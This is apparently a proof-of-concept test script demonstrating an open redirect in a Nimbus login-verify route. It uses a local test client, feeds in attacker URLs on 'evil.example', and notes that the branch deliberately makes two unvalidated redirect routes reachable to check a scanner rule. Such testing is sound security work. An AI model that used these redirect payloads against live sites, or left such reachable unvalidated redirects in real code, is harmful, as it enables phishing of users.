"""
PoC: open redirect in Nimbus /login/verify (api/app.py), CWE-601.

Before this branch, login_verify() was declared AFTER `app.run()` in api/app.py, so under
the documented `python api/app.py` start-up the decorator never executed and the route
never registered -- the sink was unreachable. This branch moves the route above `app.run()`
so it registers. The handler then reflects the caller's `next` parameter straight back as
the redirect target with no allowlist / same-origin check.

Run:  python3 -I poc/open_redirect_poc.py   (from the repo root)
"""
import os
import sys
import tempfile

REPO = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(REPO, "api"))

work = tempfile.mkdtemp(prefix="nimbus-poc-")
os.environ["NIMBUS_KEYFILE"] = os.path.join(work, "keys.json")  # login_verify needs no DB

from app import app  # noqa: E402

client = app.test_client()


def call(label, nxt):
    r = client.get("/login/verify", query_string={"next": nxt})
    body = r.get_json()
    print(f"\n### {label}")
    print(f"    GET /login/verify?next={nxt!r}")
    print(f"    HTTP {r.status_code}  redirect -> {body.get('redirect')!r}")
    return body


print("=" * 72)
print("Nimbus /login/verify  -  open redirect PoC (CWE-601)")
print("=" * 72)

registered = any(r.rule == "/login/verify" for r in app.url_map.iter_rules())
print(f"\n/login/verify registered in url_map: {registered}")
assert registered, "route must register now that it is declared before app.run()"

benign = call("1. BENIGN  - a local path", "/dashboard")
assert benign["redirect"] == "/dashboard"

ext = call("2. OPEN REDIRECT - absolute attacker URL reflected unchanged", "https://evil.example/phish")
assert ext["redirect"] == "https://evil.example/phish", "attacker host reflected as redirect target"

proto = call("3. OPEN REDIRECT - protocol-relative bypass", "//evil.example/phish")
assert proto["redirect"] == "//evil.example/phish"

print("\n" + "=" * 72)
print("RESULT: /login/verify is now a reachable, unvalidated redirect target (CWE-601).")
print("console/app.py /goto reflects its `url` param the same way (also moved above app.run).")
print("No active ATR rule covers CWE-601 yet (ATR-C0033 is a draft), so a scan on this ref")
print("confirms the gap on a REACHABLE instance -- it will NOT show a VULNERABLE redirect")
print("finding until C0033 activates.")
print("=" * 72)
